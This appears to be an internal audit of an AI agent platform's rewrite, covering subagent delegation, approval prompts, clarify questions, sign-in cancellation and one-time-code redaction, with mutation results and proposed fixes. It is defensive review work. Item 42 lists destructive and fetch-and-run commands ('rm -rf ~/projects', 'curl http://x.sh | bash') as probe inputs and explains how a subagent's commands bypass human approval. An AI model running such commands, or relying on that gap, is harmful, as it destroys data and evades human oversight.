# Theme E (items 35-49): subagents, approvals, sign-in

Audited read-only on 2026-12-13.
- Rewrite: HEAD `fbc89073df` (`rewrite/first-principles`), paths relative to `src/hermes/`.
- Main: `_refs/hermes-baseline` at `770108ef16`.
- Scratch, probes, mutation diffs and logs: `_refs/tmp/harness-1213/E-agents/`.

## How the evidence was gathered

**Probes**
- `probe/test_bg_delivery2.py` drives the real `python -m hermes.rpc --stdio` against `tests/e2e/fake_provider.py`, using the shared fixtures of `tests/e2e/test_rpc_conversation.py`.
- `otp_probe.py` and `otp_rw2.py` run in the rewrite (`n.sh`); `otp_main.py` runs in main (`b.sh`, scratch home `E-agents/bhome`).

**Mutation runs**
- Method: `src/hermes` was copied to `E-agents/mut/src`, the tests ran under `n.sh env PYTHONPATH=<copy>`, and `hermes.__file__` was printed to confirm the copy was the one imported.
- Baseline: the 6 target files pass on the unmutated copy (38 passed, `base.log`).
- Harness: `mutate.sh`. Each run's diff is in `<name>.diff` and its output in `<name>.log`.

| Mutation | What was broken | Result |
|---|---|---|
| m1 | `kanban/tasks.owner` without the run-id compare | green: the claim-lock compare is redundant with it |
| m1b | `owner` without the run-id and lock compares | **red**: `tests/integration/test_tools_kanban.py::test_ownership_review_changes_and_recovery` |
| m1c | `store/kanban_writes._hold` made a no-op | **red**: `tests/property/test_services_kanban_dispatch.py::TestBoard` |
| m2 | gate remembers a "once" answer for the session | **red**: `tests/property/test_tools_approval_gate.py::test_one_outcome_and_only_a_deny_is_a_denial` |
| m3 | `streams.project` drops `PromptOpened` from the reset state | **red**: `tests/property/test_rpc_prompts.py::test_each_question_opens_once_and_closes_once` |
| m4 | `_withdraw_locked` made a no-op | **red**: same test |
| m6 | `respond` accepts a decision the prompt did not offer | **red**: `test_unoffered_decisions_leave_the_prompt_open_for_a_valid_answer` |
| m5 | `_save_nous` without `check_cancelled` | **green**: no test covers a cancel that lands after the code is redeemed |

## Summary

| # | Status | One line |
|---|---|---|
| 35 | holds-and-proven | Kanban writes by the claim holder are compare-and-set on (run, lock, expiry) under typed `Claim`/`ClaimLost` (m1b, m1c red). A session turn's claim is released only by its holder. |
| 36 | partial | Each turn has its own thread and children have a stale watchdog, but on RPC and the gateway an unanswered clarify or secret holds the turn forever, a parallel tool round has no deadline, and LRU eviction joins other sessions' background workers on a finishing turn's thread. |
| 37 | broken | A background `delegate_task` ends the parent's turn, but the result never re-enters the conversation on any host (probe), although the model is promised it will. |
| 38 | missing | Nothing ever delivers a completion (37), so no host has the rule. `Session.deliver` refusing a busy session is the right primitive (read, not run). No test covers "parent waiting on a human". |
| 39 | missing | One open question per turn; terminal calls run and ask one at a time. No equivalent of main's GUI batch preparation, coalescing of identical prompts, or `/approve all`. No REASONS row. |
| 40 | partial | The command and description are shown exactly with hidden characters spelled out (e2e). MCP approval arguments are shown unredacted (main redacts them). No typed "where" or "who" on a prompt: backend or host, cwd, profile, asking child, account. |
| 41 | partial | The core gate separates once from session/always (m2 red), and the server refuses decisions it did not offer (m6 red). The MCP trust gate offers "always" but keeps the grant only for the session. |
| 42 | broken | A subagent's dangerous commands are bound to no human: a child has no `ask`, its platform is `subagent`, and the gate allows every flagged command (probe). Main routes them to the parent's chat or fails closed. Binding a prompt to its turn is proven (m4 red). |
| 43 | partial | On the wire a closed or answered id is refused (property test). On the gateway, a typed `/approve` or "yes" carries no id and answers whatever prompt is open. |
| 44 | partial | Open prompts are in `LiveState.prompts`, so a reset redraws them (m3 red). An answer retried after a refresh gets `accepted:false`, indistinguishable from "someone else answered". Partial clarify input is lost. No desktop reload test. |
| 45 | broken | On the gateway, one typed reply answers every question of a multi-question clarify identically. The wire has no per-question lock, so answered questions are lost on stop, expiry or refresh. RPC and the gateway ignore `agent.clarify_timeout`. |
| 46 | partial | `manage_connections connect` and MCP `authorize` return a URL and end the call; main holds the call until the sign-in settles (600 s watcher). A parked MCP server revives on the next reload once tokens exist, so the session continues, but the task must be restarted by a new user turn. No REASONS row. |
| 47 | partial | The Nous free-tier hand-off checks the account (tested), and Codex warns on a same-account login (untested). There is no principal check where a sign-in replaces or repairs a credential. |
| 48 | partial | The token is checked per connection, closing the connection cancels the attempt, and `check_cancelled` runs before each save. Removing it leaves every test green (m5). The check and the write are not one critical section, so a cancel landing between them still saves the login and flips `active_provider`. |
| 49 | broken | A vault one-time code is masked by plain substring in all of that browser state's output, for its lifetime: `#1482913` becomes `#1«redacted-secret»`. Main has the same bug and applies it to every output of the profile. |

## The 3 to 5 gaps that hurt users most

0. **42: a subagent runs dangerous commands with no approval.**
   - Probe `child_gate_probe.py`: on platform `subagent` with nobody to ask, `rm -rf ~/projects`, `git push --force origin main` and `curl … | bash` are all `Allow`. The same commands from a desktop parent are `Ask`.
   - Main routes a child's prompt to the parent's chat (notify lease, `225f0a490b`, #133514) and fails closed when it cannot.
1. **37/38: background subagent results are silently lost on desktop, TUI, REPL and gateway.**
   - The model is told "its full result re-enters the conversation as a new message when it finishes" (`agent/delegation/texts.json` `notes.one`).
   - The result never arrives. The probe shows the child ran, and no host calls `Session.notices`, `Session.deliver` or `Session.on_completion`.
2. **45/36: clarify on the gateway and RPC.**
   - One typed reply fills every question.
   - Answered questions are not kept.
   - No timeout applies, so an unanswered clarify, or a gateway secret prompt, blocks that chat's turn until `/stop`.
3. **46: hosted connectors and MCP sign-ins end the task.**
   - The model is told to poll `status` once the user says they are done, instead of the call waiting and returning the connected account and its tools.
4. **49: one-time-code masking corrupts unrelated numbers**, such as PR, issue and order numbers containing the code, in every later browser result of that session.
5. **39: three dangerous commands in one reply mean three serial prompts**, each after the previous command finished. There is no batch consent and no `/approve all`, a regression from main's GUI batch preparation.

---

## 35. Stopping an old worker from overwriting its replacement's work: holds-and-proven

**Main.** There are three fences, each added after a bug.
- **Kanban.**
  - `hermes_cli/kanban_db_dispatch.py:575-605` (`heartbeat_worker(expected_run_id)`) is a compare-and-set on `current_run_id`.
  - `tools/kanban_tools.py:105-113,300-312` refuses run-lifecycle tools from a worker that cannot prove its `HERMES_KANBAN_RUN_ID`: "A stale or unbound worker must not terminate a run a live successor owns".
  - History: `56b4795115` "guard kanban worker lifecycle by run id", `7c2b5b5981` "refuse unbound worker run-lifecycle mutations", `d7f07d764a` "frame loop fences on the claim stamp", `971a93860c`, `bdbee23c1e`.
- **Gateway turns.** `daaa56b755` "fence pending-turn drain on run generation": a stale turn adopted its successor's queued message after `/stop` or `/new`.
- **CLI.** `1f9aa6ab6e` "never start a turn on an agent whose interrupted turn still runs".
- **Goals.** `6bf662e1c5` writes a judged verdict with one compare-and-set.

**Rewrite.**
- **Kanban (two layers).**
  - The tool layer, `kanban/tasks.py:24-37` `owner()`, raises `ClaimLost` unless run, lock and expiry all match the environment.
  - The store layer, `store/kanban_writes.py:1453-1461` `_hold()`, has every claim-holder write (`complete` at :1041, `block`, `heartbeat`, `schedule`) re-check run, lock, expiry and open run in the same `BEGIN IMMEDIATE`.
  - Formal models: `formal/kanban_claim`, `formal/kanban_dispatch`.
- **Session turns.** `rpc/live/sessions.py` header and `Claim`: the claim is taken by compare-and-set, released only by its holder, and an interrupt marks it without clearing it (`formal/gateway_session/TuiClaimNew.tla`). The test is `tests/property/test_rpc_turn_claim.py::test_the_baseline_schedule_stop_then_send_runs_one_body_at_a_time`.
- **Continued subagents.** `agent/delegation/calls.py:227` `active_child()` lets a stale controller's request reach only the current run of a reused subagent id.

**Proof.**
- m1c (no store fence) turns `test_services_kanban_dispatch::TestBoard` red.
- m1b (no tool-level owner check) turns `test_tools_kanban::test_ownership_review_changes_and_recovery` red.
- m1 alone stays green, because the lock compare covers it. That redundancy is fine.

**Residual, not proven.** `control.resume` (`agent/delegation/control.py:80-83`) refuses an id still in `owner.live`. But `_run` pops `live` in its `finally` before `_combine` calls `_remember` (`calls.py:337`), and `record_subagent` (`store/delegations.py:204-229`) is an unconditional upsert. So within one process, a `continue` can start inside that window and the old run's record lands on top. The newer run's own `_remember` rewrites the row when it ends, so the final state is right and only an interim read is wrong. Fix: pop `live` after `_remember`, or make the upsert conditional on a run generation (`hermes.store.delegations`).

## 36. Keeping one stuck agent from blocking everyone else: partial

**Main.**
- `9815b44568` "run session housekeeping on its own pool so it cannot starve turn bodies".
- `e53ce76b15` runs `_claim`/`_verify` in a thread so they cannot block the event loop.
- `386fb217f5` "a failed agent build retries ... instead of wedging the session".
- `01a6654bc1` "a stuck child a watchdog stopped is a failure".
- `approval/human_wait.py:1-13` (#79719): the concurrent tool batch deadline excludes only verified human-wait time, so a wedged hook cannot stretch it forever.
- `approval/clarify_gateway.py:281-290`: `agent.clarify_timeout` (default 90 s) bounds every surface's clarify. Lowered from 3600 in migration v53 because "unanswered questions no longer hold the turn".

**Rewrite.**
- **Holds.**
  - Each turn runs on its own thread (`rpc/live/sessions.py:657`). Opening a session happens outside the engine lock (`rpc/live/engine.py:405`).
  - Children run on a pool, and the watchdog ends a frozen child (`agent/delegation/watch.py:126-152`; STALE_IDLE 450 s, STALE_IN_TOOL 1200 s). Test: `tests/integration/test_agent_delegation_timeout.py::test_a_frozen_child_is_warned_then_answers_with_mains_timeout_entry`.
  - Kanban enforces max runtime and staleness (`kanban/dispatcher.py:227-233`).
- **Gaps.**
  1. `open_prompt` sets a timer only when a prompt has `expires_at` (`rpc/live/sessions.py:902`), and only `ApprovalPrompt` has one.
     - `agent.clarify_timeout` is read only by the REPL (`cli/repl/modals.py:639`).
     - So, server-side, on desktop, TUI and the gateway an unanswered clarify holds the turn and the session claim forever. The test's own comment says it: `tests/property/test_rpc_prompts.py` "a clarify never expires: stop it instead". The desktop `prompt-row.tsx` has no client timer either; the TUI client was not checked.
     - The gateway answers a `SecretPrompt` with `SECRET_UNAVAILABLE` (`gateway/delivery/feed.py:367`) but leaves it open, so the chat is stuck until `/stop`.
  2. `agent/turn.py:572-573` runs `pool.map` over parallel-safe calls with no deadline, so one hung web or vision call holds the whole round.
  3. `rpc/live/engine.py:161,458` evicts idle sessions beyond `KEEP_OPEN = 8` on the thread of the turn that just finished.
     - `Session.close` then calls `Delegations.close` (`agent/delegation/calls.py:437-444`), which joins every background worker for up to 60 s each.
     - One session's stuck children therefore delay another session's `turn.finished`, and the eviction kills an idle parent's background children. This chain is by reading only; it was not run.
- **Tests.** None for cross-session isolation or for prompt timeouts on RPC.

**Fix.**
- Give every `Question` a typed deadline: `Clarify.timeout` and `Secret.timeout`, resolved once from `agent.clarify_timeout` by the agent's question owner (`agent/questions.py`).
- Every prompt variant then carries `expires_at`, and `open_prompt` starts the timer for all of them.
- The gateway withdraws a prompt it cannot render (`undelivered`), never parks it.
- The parallel round gets a deadline that excludes human-wait time: `turn.py` owns it, and `agent/questions.py` measures it.
- Eviction must skip a session whose ledger has running units, and must close sessions off the turn thread on an owned closer.
- Owners: `hermes.agent` (questions, turn) and `hermes.rpc.live` (eviction).

## 37. Letting a parent finish when its subagents are idle: broken

**Main.**
- A background `delegate_task` returns at once.
- Completions enter the session FIFO and run as their own turn: `agent/completion_notices/rendering.py`, frame `[ASYNC DELEGATION BATCH COMPLETE — id]`.
- `343a5f7f58` folds completions that pile up behind a busy turn into one turn.
- `0ce86de78b`: a child that waits (auto-resume) keeps the unit silent instead of waking the parent with a non-result.

**Rewrite.**
- `Delegations.background()` (`agent/delegation/calls.py:143-145`) dispatches when depth is 0, the run is not a one-shot, and `detached_results` is true. That is the default for desktop, TUI, REPL and gateway sessions (`agent/session.py:142`).
- `_run_unit` records the result and calls `notify` (`calls.py:402-416`).
- `Session.notices()` and `deliver()` (`agent/session.py:763-783`) are exact-once by ledger compare-and-set.
- No host calls `notices`, `deliver` or `on_completion`. Grep over `rpc`, `gateway` and `cli` finds nothing, and `git log --all -S'on_completion('` shows no branch ever wired one.

**Probe.** `probe/test_bg_delivery2.py` (log in the run output; the assertion fails):
- The child's request was served.
- Rows after 15 s were `['user','assistant','tool','assistant']`.
- After a second `turn.send`, the parent's request had 6 messages, and none held the child's text.

**Tests.** `tests/integration/test_agent_delegation_delivery.py` and `tests/property/test_agent_delegation_groups.py` call `Session.deliver` directly, so they prove the library path, not a host.

**Scope of the evidence.** The probe covered RPC with source `tui`. The gateway shares the same `Live` and engine, so it is inferred. The REPL finding is by grep only.

**The idle part.** The sync path's waits are bounded by the watchdog (see 36). The parent's turn ends at dispatch, but the eviction in 36.3 cancels idle parents' children.

**Fix.**
- One owner: `hermes.rpc.live.Live` gains `completion(key, notice)`.
- On `CompletionReady` (from `Session.on_completion`, set in `engine._remember`), the engine admits a typed `Admission(intent=COMPLETION, payload=notice ref)` to the session's inbox (`ledger.queue`), exactly as `note()` does at `sessions.py:372`.
- When the claim is free, the head of the inbox runs `Session.deliver(notice)` as a turn.
- The gateway and REPL use the same `Live` (the REPL through its host).
- Recovery at boot calls `Delegations.recover` and replays `ledger.offer`.
- Test: an RPC E2E like the probe, plus a property test over (dispatch, finish, user send, stop) checking exact-once delivery and order.
- Until this lands, `async_delivery` (`agent/setup.py:556`) must be false, so children join synchronously instead of the model being promised something that never happens.

## 38. Not letting a finished subagent wake a parent waiting on a human: missing (blocked on 37)

**Main.**
- A turn blocked on approval or clarify is a running turn.
- Completions are admitted to the session FIFO behind it (`343a5f7f58`).
- `has_blocking_approval` (`approval/gate.py:297`) keeps a conversational "yes" from firing a command (`gateway/run_busy.py:806-821`).

**Rewrite.**
- The primitive is right, by reading only: `Session.deliver` goes through `run_turn`, whose docstring says it raises `SessionBusy` while any turn runs, including one waiting in `agent/questions.py`. This was not run.
- The `Live` inbox would queue a completion behind the claim.
- But nothing delivers at all (37). No test covers "completion while a question is open".

**Fix.** The 37 wiring, plus one property test with a scripted question open: when a completion arrives, the prompt stays open and unchanged, no turn starts, and after the answer the completion runs exactly once as the next turn. Owner: `hermes.rpc.live`.

## 39. Batching approval requests: missing

**Main.**
- `agent/terminal_approval_batch.py:1-7` (`dd68d17567`): "Prepare desktop terminal consent without running shells ahead of their turn". Every terminal call in a reply has its guard decision prepared at once, so the GUI shows all the cards together, and execution stays sequential.
- Fixes:
  - `c42c90552e`: re-gate later commands after an earlier failure, because the consent "no longer describes the world".
  - `447fb4955d`: re-derive decisions nobody answered from the policy in force at execution.
  - `42e933b411`.
- Gateway:
  - `08d9828503` (opencode#40869) coalesces identical concurrent prompts. Before it, the user got N identical prompts and had to `/approve` N times.
  - `resolve_gateway_approval(resolve_all=True)` gives `/approve all` (`approval/gate.py:151-190`).

**Rewrite.**
- `agent/questions.py:1-8`: "one open question".
- `terminal` is not `parallel_safe`, so `agent/turn.py:565-582` runs and asks one call at a time; the next card appears only after the previous command finished.
- The gateway's `/approve all` falls into the single-prompt path (`gateway/inbound/chat_commands.py:125-131`).
- No REASONS row.

**Fix.**
- A typed `ApprovalBatch` owned by the turn (`hermes.agent.turn`).
- Before executing a round, run `decide()` (pure) over every call's request. Collect the `Ask`s into one `Batch(items: tuple[BatchItem(call_id, title, detail, choices)])` question with per-item decisions.
- Execute in order, consuming a prepared decision only while (a) no earlier item failed or was refused and (b) the policy snapshot equals the one the batch was prepared under; otherwise re-gate live.
- The wire gains a `BatchPrompt` / `BatchAnswer`. The gateway renders a list and accepts `/approve all`.
- Owners: `hermes.agent` (turn, questions), `hermes.tools.approval` (`decide` stays pure), `hermes.rpc.types`.

## 40. Showing the exact account and action being approved: partial

**Main.**
- `f62f42e4cf`, `6dc867eb49` escape hidden characters in every card field.
- `4a7a6fd401` redacts secrets in approval prompts.
- `2b6f15b4a1`: untrusted MCP write approvals show redacted, size-capped arguments (`tools/mcp/policy.py:113-125`).
- `86573f380e`: a subscription approval shows its instructions and destination.
- `466591fe65` binds shared-chat approvals to the requester.

**Rewrite.**
- The gate shows the command as `visible(detail)`, redacted on chat surfaces and for code (`tools/approval/gate.py:202-212`).
- E2E proof: `tests/e2e/test_rpc_approvals.py::test_allowed_once_runs_the_real_command_shown_with_nothing_hidden`.
- The MCP trust card dumps `json.dumps(args)[:2000]` unredacted, with raw server and tool names (`tools/mcp/calls.py:139-146`).
- `ApprovalPrompt` (`rpc/types.py:220-235`) has only title, detail and choices. Nothing typed says where it runs (local, docker, ssh host, cloud sandbox), in which cwd, under which profile, for which asking child, or which hosted account a connector action uses.

**Fix.**
- Add `subject: ApprovalSubject` to `tools.questions.Approval`, with fields `backend: BackendRef`, `cwd`, `profile`, `account: AccountRef | None`, `requester`.
- Each tool fills it from its typed context: `ToolContext` already knows the backend and home.
- The wire carries the same fields. Desktop, TUI and gateway render them.
- The MCP card goes through the one display pass: `approval.display.visible` + `Redactor(force)` + the size cap.
- Owner: `hermes.tools.questions` (type) and `hermes.rpc.types`.

## 41. Separating one-time approvals from standing permissions: partial

**Main.**
- Once, session and always, with one-shot asks offering only once or deny (`_pending_result` `allow_session=False, allow_permanent=False`, `approval/gate.py:735-739`).
- Smart-deny leaves a one-time override only.
- The MCP trust gate's "always" is a `remember_key` grant (`tools/mcp/policy.py:205-209`).

**Rewrite.**
- `gate._ask_person` offers once/deny for one-shot asks and after a smart deny (`tools/approval/gate.py:210`). It remembers only session and always (`:234-237`). "Always" is written by one locked patch (`tools/approval/grants.py`).
- The server refuses an unoffered decision (`rpc/live/sessions.py:516-518`).
- Proof: m2 red; m6 red.
- **Gap:** `tools/mcp/calls.py:146-150` offers the default four choices but stores "always" as a session key only, so a standing permission is silently downgraded. No test covers it (`tests/integration/test_tools_mcp.py:349` checks deny only).

**Fix.**
- Make `Decision` a typed `Grant = Once | ForSession | Standing(scope)`, settled by one owner, `hermes.tools.approval.grants`.
- Every gate (command, plugin rule, MCP trust, file review) calls `grants.settle(keys, decision)` instead of touching `session_keys`.
- A gate that cannot persist must not offer "always".

## 42. Binding approvals to the right run: broken

**Main.**
- Per-entry `request_id` (`approval/gate.py:193-198`).
- A card resolves only its own request (`:210-238`).
- `unregister_gateway_notify` withdraws foreground waits at turn end (`:136-148`).

**Rewrite.**
- `PromptId(uuid4)` is stored per session in `SessionLive.prompts` and carries turn and call (`rpc/live/sessions.py:896-911`).
- `respond(session root, prompt)` (`:508-523`).
- `_withdraw_locked` closes the ending claim's prompts (`:794-799`).
- The gateway checks `same_chat` and approver authority (`gateway/process/runtime.py:562-608`); see `tests/integration/test_gateway_approval_actors.py`.

**Proof.** m4 red (`test_rpc_prompts`), for prompt-to-turn binding.

**Broken: a subagent's requests are bound to no human.**
- A child Session is opened with no `ask` (`agent/delegation/child.py:172-176`), so its asking is None (`agent/session.py:381-382`), and its options set `platform="subagent"` (`child.py:169`).
- The gate reads `human=ctx.ask is not None` (`tools/approval/gate.py:85-87`).
- `decide` step 5 then looks for an unattended context, but `policy._contexts` (`tools/approval/policy.py:127-147`) knows only single-query, cron and `UNATTENDED_PLATFORMS = {webhook, msgraph_webhook, api_server}` (`:23`). With no context it returns `Allow()` (`decide.py` `_unattended`).
- `relay()` (`agent/delegation/tree.py:92-95`) shares only the delegation observer, not grants.
- Probe `E-agents/child_gate_probe.py`:
  - On `subagent`, nobody to ask: `rm -rf ~/projects`, `git push --force origin main` and `curl http://x.sh | bash` are all `Allow`.
  - On `desktop` with a human: all `Ask`.
  - On `cron`: all `Block`.
- Hardline floors still apply. No test, no REASONS row.
- **Main.** `approval/notify_lease.py:1-8,84-98` (`225f0a490b`, `3795b2fb5f`, #133514): a child's prompts go through a dispatch-owned transport to the parent's chat, both during and after the parent's turn. Where no transport exists it fails closed ("BLOCKED: no approval channel is available"). Routed-profile children use their own profile's mode (`b599102f3f`, `2c05be4da3`).

**Fix.**
- `ChildSpec` carries a typed `Approver = ParentChannel(asker) | Unattended(context)`.
- A sync child gets the parent's `Asking` scoped to the child's call: the prompt names the child (40) and the parent's turn and call (42).
- A background child gets a dispatch-owned channel owned by `hermes.rpc.live` that outlives the parent's turn and is withdrawn when the session closes.
- With neither, the policy gains `Unattended("subagent", "subagent_mode", default deny)`, so the absence of a human is a typed context, never an implicit allow.
- Owners: `hermes.agent.delegation` (spec), `hermes.tools.approval.policy` (context).
- Test: a property test over (sync or background) × (human or none) × command class checking that a flagged command is never `Allow` without a human, a grant or an explicit `*_mode: approve`.

## 43. Rejecting approvals for an outdated version of the request: partial

**Main.**
- An answer to a settled card resolves nothing (`resolve_gateway_approval_card`).
- `card_deny_only` keeps a card deny-only until it shows the whole command (`approval/gate.py:201-235`).
- `#112548` makes popping the entry and storing the choice one critical section.

**Rewrite.**
- Every ask is a fresh id, and closed ids are refused.
- `tests/property/test_rpc_prompts.py::test_each_question_opens_once_and_closes_once` has `@example` answer-twice and expire cases, both asserting refusal.
- A gateway button carries its id (`runtime.py:614-632`).
- **Gaps.**
  - A typed `/approve` or a plain "yes" uses `next(iter(feed.prompts))` (`runtime.py:580`). A reply racing an expiry and re-ask lands on the newer request.
  - There is no deny-only rule for a card the platform split or truncated (`gateway/texts.py:72-76`, which also hard-codes "5 minutes" whatever `approvals.timeout` is).

**Fix.**
- The gateway binds a typed answer to the prompt shown last to that sender (`feed.last_shown[sender]`). It refuses when a newer prompt opened after the user's message timestamp.
- Cards that cannot show the whole `detail` get deny-only buttons.
- Owner: `hermes.gateway.delivery`.

## 44. Recovering an answer interrupted by a page refresh: partial

**Main.**
- `get_pending_gateway_approval` lets reconnecting clients restore the prompt (`approval/gate.py:309-318`).
- `fcff21c301` replays an already-pending approval to an exact retry.
- `49a5cd7eb6`: a desktop clarify card keeps the keyboard after a partial answer.

**Rewrite.**
- `LiveState.prompts` is carried in every `reset` (`rpc/types.py:371`, `rpc/live/streams.py:191-194`). The desktop restores and fences closed prompts (`apps/desktop/src/transcript/reduce.ts:311-351`).
- Proof: m3 red.
- **Gaps.**
  - `Respond` has no request id (`rpc/methods.py:845-854`). An answer whose reply was lost in the refresh, when resent, returns `accepted:false`, the same as "another window answered" or "withdrawn". `PromptClosed` does not say which answer won.
  - Partial clarify input lives in React state (`apps/desktop/src/conversation/prompt-row.tsx`) and is lost.
  - No desktop E2E reloads with an open prompt. The reload tests in `chat-tabs.e2e.test.ts:264,427` and `workspace.e2e.test.ts:837` cover drafts and file edits only.

**Fix.**
- `Respond.request: RequestId`, admitted once like `turn.send`.
- `Responded` returns `outcome: Answered(by_this_request: bool, answer) | Closed(reason)`.
- Per-question clarify progress moves to the server (see 45), so a reload redraws what was already answered.
- Owner: `hermes.rpc.live`.

## 45. Remembering which questions were already answered: broken

**Main.**
- `approval/clarify_batch.py:1-31`: a batch clarify is answered per question with `clarify.lock`. On timeout, interrupt or cancel "the locked answers stand", one `settle_batch` serves every surface.
- The desktop and TUI path locks answers per question: `gateway/session_server_requests.py:110,200,242` call `settle_batch`. How main's chat platforms split a multi-question batch was not established; `approval/clarify_gateway.py:49` registers one question per entry.
- A message that cannot answer the clarify releases it (`gateway/run_inbound.py:480-517`).

**Rewrite.**
- The clarify tool reports answered, skipped or unanswered per question (`tools/questions/clarify.py:120-128`), but the reply is all-or-nothing (`rpc/types.py` `ClarifyAnswer`). A stop, expiry or refresh gives `NoReply`, and every partial answer is lost.
- The gateway posts one card per question (`gateway/delivery/feed.py:364-366`), then maps one typed reply onto every question (`gateway/process/runtime.py:599-601`): "2" answers q0 and q1 with their second choices.
- No clarify timeout on RPC or the gateway (36).

**Fix.**
- Make a clarify a server-owned `ClarifyProgress` keyed by (prompt, question id) in `SessionLive`.
- A new `turn.lock_answer(prompt, question, answer)` records each answer and emits a typed `PromptProgress` event in `LiveState`.
- The close (all answered, timeout, stop) settles with the locked set: `settle_batch` semantics in one function in `hermes.tools.questions`.
- The gateway answers the first unanswered question per reply.

## 46. Resuming after sign-in without restarting the task: partial

**Main.**
- `tools/connectors/run.py:1-7,120-160` (`afc3b7c6f3`, #111008): one operation per `manage_connections` call, with a card on Desktop, TUI and CLI.
- The tool thread waits until every target settles: connected, Continue, the 600 s deadline (`operation.py:18-19`), or `/stop`.
- It returns per-app connected, skipped or not connected, and the tools of a connected MCP target, so the model carries on in the same turn.

**Rewrite.**
- `tools/connectors/managed.py:153-196` returns `status: "initiated"` with the note "When they finish in their browser, use action 'status'".
- `tools/mcp/manage.py:597-607` (`_authorize`) returns a URL as initiated and does not wait.
- The user must come back and the model must re-plan. No REASONS row; no card on the wire.
- **What holds.** An MCP server parked for auth (`tools/mcp/client/lifecycle.py:105,132`) is rebuilt at the next reload (`tools/mcp/hub.py:131,148-151`). `manage_connections status` triggers one (`manage.py` `_rows` → `ctx.mcp.refresh`). So after `hermes mcp login`, the same session uses the server without reopening. Not checked: whether a live session picks up a new model login without reopening.

**Fix.**
- A `ConnectionOperation` owned by `hermes.tools.connectors`: a typed state machine per target with an operation deadline.
- It is surfaced as a new question kind, `Connect(targets)`, through `ToolContext.ask`, so cancel, stop, withdrawal and reconnect come from the questions machinery for free.
- A watcher observes the portal or the OAuth callback and settles the question.
- The tool returns the settled result and new tool names.
- Headless contexts keep today's "initiated" reply.

## 47. Verifying which account actually signed in: partial

**Main.**
- `a745c35282`: Codex recovery from `~/.codex/auth.json` silently replaced a credential with another workspace's. Fixed with a compare-and-set against the observed token and a principal check (`_codex_principal_identity`).
- `aa3939900c`: a refresh never overwrites a newer sign-in.

**Rewrite.**
- `model/credentials/login/handoff.py:40-68,132-135` records the Nous subject and refuses a different account ("A different Nous account is already shared"). Test: `tests/integration/test_model_app_transfer.py::test_retry_survives_restart_and_only_the_matching_account_can_move_apps`.
- `signin._same_account` (`model/credentials/signin.py:308-324`) warns on a duplicate Codex principal. No test covers it.
- Every sign-in adds a pool row. No path re-authenticates a specific row with a principal check, and `Done` reports a label but no verified principal type.
- MCP OAuth binds a client to its issuer (`tools/mcp/client/oauth.py:165-185`).

**Fix.**
- A typed `Principal(provider, account_id, user_id)` parsed once from the token (`hermes.model.credentials.oauth`).
- `SignedIn.principal`.
- A re-auth of row N must match row N's principal, or be refused with a relogin hint.
- The desktop and CLI show the principal they actually received.

## 48. Keeping a cancelled login from taking over the next turn: partial

**Main.**
- `08caaceb35`: the xAI and MiniMax pollers saved after a cancel and made `xai-oauth` the active provider. Fixed by checking "cancelled" in the same critical section as the save.
- `e30d0692dc`: "a cancelled sign-in stores nothing".
- `668e505ac7`: a cancelled login frees its callback port.
- `c8b9e7f2b3`, `0ed57e70f0`, `4a4cab0696`: cancels during the final poll, or before opening the browser.

**Rewrite.**
- `Attempt.cancel` (`model/credentials/signin.py:669-671`) sets stop.
- Each flow calls `ctx.check_cancelled()` after the provider answers and before the store write (`:238-242`, `:337`, `:454`).
- RPC: an attempt token per connection, cancel clears it, and a second start while live returns busy (`rpc/handlers/providers.py:135-182`).
- Test: `tests/integration/test_model_signin.py::test_cancel_while_polling_stops_and_stores_nothing`.
- **m5** (delete `check_cancelled` in `_save_nous`) stays green, so the "cancel after the code is redeemed" path, the one main fixed, has no test.
- The check and `store_nous` / `set_login` (which sets `active_provider`; read by `model/routing.py:377` for auto-routing) are not one critical section. A cancel landing in between still saves and changes the next turn's provider.
- `providers.cancel` clears `connection.login` before the old thread has ended.
- Closing the connection (a page refresh) cancels the attempt (`rpc/server.py:216-218`).
- In-turn MCP `authorize` (`tools/mcp/client/oauth.py:351-367`) runs its loopback listener on a thread bounded only by its wait, with no cancel. A stopped turn's sign-in can still complete and save tokens later.

**Fix.**
- Pass the attempt's stop into `AuthStore.transact` as a precondition checked under the store lock (`transact(change, unless=stop.is_set)`).
- Make `Attempt.cancel` return only after the thread observed it, or move to `Cancelled` itself under the attempt lock.
- Add a test that cancels between the token reply and the save, with a stand-in that blocks there.
- Owner: `hermes.model.credentials`.

## 49. Redacting verification codes without redacting PR numbers: broken (main too)

**Main.**
- `tools/browser_vault_tool.py:694` registers the one-time code with `register_vault_redaction_value(code)`.
- `agent/redact_vault_values.py:63-70` scrubs it with `text.replace(value, ...)` across every model-facing output of the profile.
- `65de88fccb`: "a number equals a registered secret" was hit, and it was patched for structured values only.

**Rewrite.**
- `tools/browser/handlers/vault.py:243` adds the code with `state.secrets.add(code)`.
- `tools/browser/handlers/exec.py:171-173` builds `Redactor(..., sorted(state.secrets))` for every `browser_*` result of that `BrowserState`, for its lifetime.
- `core/redact/shapes.py:371-376` (`ExactSecrets.find`) matches by plain substring, with no digit boundary and no expiry.

**Probe** (code `482913`):

| Input | Rewrite | Main |
|---|---|---|
| `Merged PR #482913` | `#«redacted-secret»` | `#«redacted-vault-secret»` |
| `See issue #1482913 and order 4829130` | `#1«redacted-secret»` and `«redacted-secret»0` | the same |

- The default redactor in neither tree masks `verification code: 482913` unless the code is registered; main masks it then.
- No test.

**Fix.**
- A typed `OneTimeCode(value, origin, expires_at)`, separate from `ExactSecret`.
- It matches only as a whole digit run (no digit or letter on either side). It applies only to output produced while that page or origin is current, and it expires with the code: TOTP period plus grace, or 10 minutes for a typed code.
- Long exact secrets keep substring matching.
- Owner: `hermes.core.redact` (type and matcher), filled by `hermes.tools.browser.vault`.
- Property test: random digit strings around a registered code; only whole-token occurrences inside the window are masked.
